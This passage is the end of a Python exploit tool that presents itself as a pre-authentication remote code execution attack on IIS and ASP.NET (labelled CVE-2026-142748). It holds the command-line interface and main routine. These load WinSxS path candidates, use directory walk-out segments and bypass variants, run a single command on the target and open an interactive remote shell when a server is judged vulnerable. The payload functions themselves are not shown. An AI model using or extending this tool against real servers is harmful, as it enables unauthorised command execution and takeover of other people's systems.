    with open(path, encoding="utf-8") as fh:
        return [line.split("#", 1)[0].strip() for line in fh if line.split("#", 1)[0].strip()]

def main():
    p = argparse.ArgumentParser(
        description="NemesIIS (CVE-2026-142748) — Pre-Auth RCE for IIS + ASP.NET Framework"
    )
    p.add_argument("-u", "--url", required=True, help="Target base URL (its path, e.g. /owa, is the application root)")
    p.add_argument("--timeout", type=int, default=20)
    p.add_argument("--verify", action="store_true", help="Verify TLS cert")
    p.add_argument("--json", action="store_true")
    p.add_argument("--walkout", type=int, default=8, help="/.../ segments used to leave the web root (default 8; raise only for roots deeper than 8 levels)")
    p.add_argument("--scan", action="store_true", help="Scan all WinSxS paths")
    p.add_argument("--bypass", action="store_true", help="Try quote/sep/token variants and all WinSxS paths")
    p.add_argument("-v", "--verbose", action="store_true")
    p.add_argument("--body", action="store_true", help="dinosn style: body marker")
    p.add_argument("--raw", action="store_true", help="Use raw sockets")
    p.add_argument("--cmd", help="Single command")
    p.add_argument("--shell", action="store_true", help="Interactive shell if vulnerable")
    p.add_argument("--proxy", help="HTTP proxy (host:port)")
    p.add_argument("--base-path", default="/", help="Application root instead of the path in --url, e.g. /owa")
    p.add_argument("--winsxs-file", help="Custom WinSxS candidates file")
    p.add_argument("--dry-run", action="store_true", help="Print requests without sending")
    p.add_argument("--nonce", help="Fixed nonce for the check request (reproducibility)")
    args = p.parse_args()
    if not 1 <= args.walkout <= 32:
        p.error("--walkout must be between 1 and 32")

    if args.base_path != "/":
        parsed = urlsplit(args.url)
        args.url = f"{parsed.scheme}://{parsed.netloc}{args.base_path}"

    global WINSXS_DIRS, WINSxS, WEBADMIN_FILES
    if args.winsxs_file:
        WINSXS_DIRS = tuple(load_winsxs(args.winsxs_file))
        WINSxS = [d if d.startswith("/") else f"/Windows/WinSxS/{d}/default.aspx" for d in WINSXS_DIRS]
        WEBADMIN_FILES = []

    if not args.json:
        print(BANNER)

    res = check(
        args.url, args.timeout, args.verify, args.json, args.verbose, args.scan, args.bypass, args.body, args.raw,
        walkout=args.walkout, proxy=args.proxy, dry_run=args.dry_run, nonce=args.nonce
    )

    if not res.get("vulnerable") and not (args.dry_run and args.cmd):
        sys.exit(1)

    winsxs = res.get("winsxs")
    use_raw = args.raw

    if args.cmd:
        print()
        print(c(f"  Exec     {args.cmd}", C.Y))
        status, out, err = exec_cmd(args.url, args.cmd, args.timeout, args.verify, winsxs, use_raw,
                                    args.walkout, args.proxy, args.dry_run)
        if err:
            print(c(f"  Error    {err}", C.R))
        elif out:
            print(out)
        else:
            print(c(f"  No output  (HTTP {status})", C.Y))

    if args.shell or (not args.cmd and res.get("vulnerable")):
        interactive(args.url, args.timeout, args.verify, winsxs, use_raw, args.walkout, args.proxy, args.dry_run)

if __name__ == "__main__":
    main()
